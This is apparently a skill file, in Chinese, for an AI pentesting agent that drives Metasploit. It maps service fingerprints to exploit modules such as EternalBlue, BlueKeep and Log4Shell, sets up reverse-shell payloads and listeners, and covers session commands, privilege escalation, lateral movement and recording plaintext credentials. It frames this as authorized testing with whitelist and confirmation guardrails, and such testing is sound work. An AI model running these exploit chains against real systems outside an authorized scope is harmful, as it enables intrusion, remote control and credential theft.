---
name: metasploit
description: Metasploit Framework exploitation chain for SOOJOY.AI console - fingerprint to module mapping, check-before-run discipline, payload and handler pairing, session handling and cleanup.
---

# Metasploit 利用链打法（SOOJOY.AI）

本环境已把 Metasploit Framework 接入为原生工具：Kali 容器内跑 `msfrpcd`（RPC `kali:55553`，口令在容器 `/data/msf-rpc.json`，600 权限），编排器通过 RPC 调用，不需要你手敲 `msfconsole`。

实测基线（2027-01-01，容器内实测）：Framework **6.5.15-dev** / Ruby 3.3.14；模块 exploit **2,738**、auxiliary **1,387**、post **437**、payload **2,651**、encoder **57**。

## 一、工具与 msfconsole 的对应关系

| 本控制台工具 | 等价操作 | 说明 |
| --- | --- | --- |
| `msf_status` | `db_status` / `version` | RPC 连通性、会话数、后台任务数；开工前先看一眼 |
| `msf_search` | `search type:exploit ...` | 关键词 + 可带 type/platform/cve |
| `msf_info` | `use <module>` + `show options/targets` | 必看：target 列表、必填项、默认 payload |
| `msf_check` | `check` | 非破坏性验证，优先做 |
| `msf_run` | `run` / `exploit` | 必须 `confirm=true`，目标必须在白名单内 |
| `msf_sessions` | `sessions -l` | 看会话 id、类型、目标 |
| `msf_session_cmd` | `sessions -i <id>` + 命令 | 取证：`id; whoami; hostname; ipconfig` |
| `msf_listener` | `use exploit/multi/handler` | 配 payload、LHOST、LPORT 起监听 |
| `msf_console` | 原生 msfconsole 语义 | `search type:auxiliary`、`show options`、`jobs` 等兜底 |

**硬性纪律**：拿到目标指纹后必须先查库（`hb_cve` / `hb_plan_tests` / `search_skill_kb` / `read_skill` / `cve_lookup` 任一）才会解锁 `msf_*`，这是后端的指纹门槛，不是建议。指纹门槛要求查的是「这个组件 + 版本」有没有真实案例，查完再决定用哪个模块，比直接 `search` 全库准得多。

## 二、指纹到模块的映射（先对号入座，不要全库乱搜）

拿到 nmap/httpx 结果后按这张表定位，再 `msf_info` 确认：

| 指纹特征 | 模块（exploit/…） | 备注 |
| --- | --- | --- |
| 445/tcp 开放、Windows、SMBv1 可协商 | `windows/smb/ms17_010_eternalblue` | `msf_check` 可先用 `auxiliary/scanner/smb/smb_ms17_010` |
| 8080 且 `/manager/html` 401 + Tomcat 版本 | `multi/http/tomcat_mgr_upload` | 需 manager 弱口令或已拿到凭据 |
| 7001/7002 Weblogic 版本 10.3.6/12.2.1 | `multi/http/weblogic_admin_handle`、`multi/http/weblogic_deserialize*` | CVE-2020-14882 / 2021-2394 系列 |
| Struts2 版本特征（`.action`、OGNL 报错） | `multi/http/struts2_*`（`s2_045`、`s2_057`、`s2_061`） | 先用 `msf_check` 或 echo 命令验证命令执行 |
| Jenkins `/script` 未授权 | `multi/http/jenkins_script_console` | 直接命令执行，注意别把 job 留在目标上 |
| Redis 6379 未授权且可写 | `linux/redis/redis_unauth_exec` | 只写临时 key，用完清理 |
| SSH 开放 + 弱口令 | `auxiliary/scanner/ssh/ssh_login` | 命中后走 `register_access(kind=ssh)` |
| RDP 3389 + 未打补丁 Win7/2008 | `windows/rdp/cve_2019_0708_bluekeep` | 有蓝屏风险，先确认授权允许 |
| VNC 5900 无认证 | `auxiliary/scanner/vnc/vnc_none_auth` | 屏幕可见即证据 |
| Spring 特征 + `/actuator` | `multi/http/spring_cloud_gateway_rce`、`spring4shell` | 版本需核对 |
| Log4j2 在 classpath（JNDI 回连） | `multi/http/log4shell_header_injection` | 需可控外连地址 |
| 3306/5432 + 弱口令 | `auxiliary/scanner/mysql/mysql_login`、`postgres/postgres_login` | 命中后登记 `kind=mysql/postgres` |

表里没有的指纹，用 `msf_search` 带上版本号或 CVE 号检索，例如 `msf_search(query="cve:2021-44228")`、`msf_search(query="weblogic", type="exploit")`。

## 三、标准六步链路

1. **识别**：`run_nmap` 或 `run_shell` 拿到端口、服务、版本、响应头；把指纹抄进台账。
2. **查库（门槛）**：`hb_cve(action="search", query="<组件 版本>")` 看真实案例与 nuclei 检出；需要打法细节再 `search_skill_kb`。
3. **选模块**：按上面的映射表定位，`msf_info(module=...)` 看 `targets` 与必填项，确认 `RPORT`、`TARGETURI`、`VHOST`、`SSL`。
4. **先检查**：`msf_check(module=..., options={...})`。注意很多 exploit 模块没有 `check`，会返回「不支持 check」——这时改用对应 `auxiliary/scanner/...` 或已加载的 nuclei 模板做非破坏性验证，验证不通过就不要 `msf_run`。
5. **再执行**：`msf_run(module=..., options={...}, payload=..., lhost=..., lport=..., confirm=true)`。一次只打一个目标；`options` 用 `msf_info` 里给出的大小写键名（`RHOSTS`、`RPORT`、`TARGETURI` 等）。
6. **收会话**：`msf_sessions` 确认拿到 session，`msf_session_cmd(id=..., command="id; whoami; hostname; ipconfig")` 留证，然后按交付要求把明文凭据、回连命令、payload 全文写进报告，并 `register_access` 登记。

## 四、payload 与 handler

- Windows 首选 `windows/x64/meterpreter/reverse_tcp`，受限环境或需要稳定交互时用 `windows/x64/shell_reverse_tcp`；Linux 用 `linux/x64/meterpreter/reverse_tcp`。
- LHOST 不要凭感觉填：先用 `reverse_shell(action="detect_lhost")` 探测本机对目标可达的地址；目标是内网主机时，LHOST 必须是入口主机（跳板）能回连的地址。
- 需要自己起监听时：`msf_listener(payload="windows/x64/meterpreter/reverse_tcp", lhost="<地址>", lport=4444)`，或 `msf_console(command="use exploit/multi/handler; set PAYLOAD ...; set LHOST ...; set LPORT ...; run -j")`。
- 端口冲突：4444 常被占用，失败就换 4445–4455，并在报告里写清实际监听端口。
- 出网受限目标（只允许 80/443 出）：用 `reverse_http(s)` payload 并把 LPORT 设成 80/443。

## 五、会话、提权与横向的边界

- 会话里只做取证与必要验证：`id`、`whoami /priv`、`hostname`、`ipconfig`、`systeminfo`、`net user`、`net localgroup administrators`；文件下载只在需要固定证据时做，用完删除。
- 提权（`getsystem`、本地 exploit）仅限授权范围，且拿到后同样要留证；失败不要反复尝试导致目标崩溃。
- 拿到会话立刻 `register_access(host=..., kind=..., user=..., password=..., via=<入口 host_id>)`，后续 `host_exec` 和内网横向都靠它；登记不替代报告。
- 在目标上不建持久化后门、不改业务数据、不清系统日志，除非授权明确要求。

## 六、清场与留痕

- 只结束自己起的会话与 job：`msf_sessions` 看清 id 后 `msf_console(command="sessions -k <id>")`、`jobs -k <id>`；不要 `sessions -K` 一把清空（可能误杀他人的授权会话）。
- 删除自己上传的临时文件、临时 Redis key、临时 JSP；确认删除结果。
- 保留证据：命令回显原文、payload 全文、监听命令、会话时间、CVE 号、模块完整路径与 options 快照。

## 七、常见坑

- `msf_status` 报 RPC 未连接：本机首次使用会自动安装 Framework 并拉起 `msfrpcd`（约 650MB、数分钟），期间工具会阻塞等待，不要重复发起；装好后容器重建会自动重装。
- `msf_check` 返回「该模块不支持 check」不等于目标安全，换 auxiliary scanner 或 nuclei 验证。
- `msf_run` 报 target 不匹配：`msf_info` 里的 `targets` 顺序是从 0 开始，必要时显式传 `TARGET`。
- 报 `confirm must be true`：这是防误触护栏，确认已 `msf_check`/已核实版本后再带 `confirm=true`。
- 报白名单拦截：目标不在授权范围，停下来向用户说明，不要换写法绕过。
- meterpreter 会话起不来的常见原因：出站被拦、LHOST 不可达、payload 架构与目标不符（x86 vs x64），逐一排除后再换模块，不要在同一个不可达地址上反复失败。
- 不要用 `msf_console` 跑全库扫描或 `db_nmap` 大段扫描，端口与服务识别统一交给 `run_nmap`，避免重复探测触发目标防护。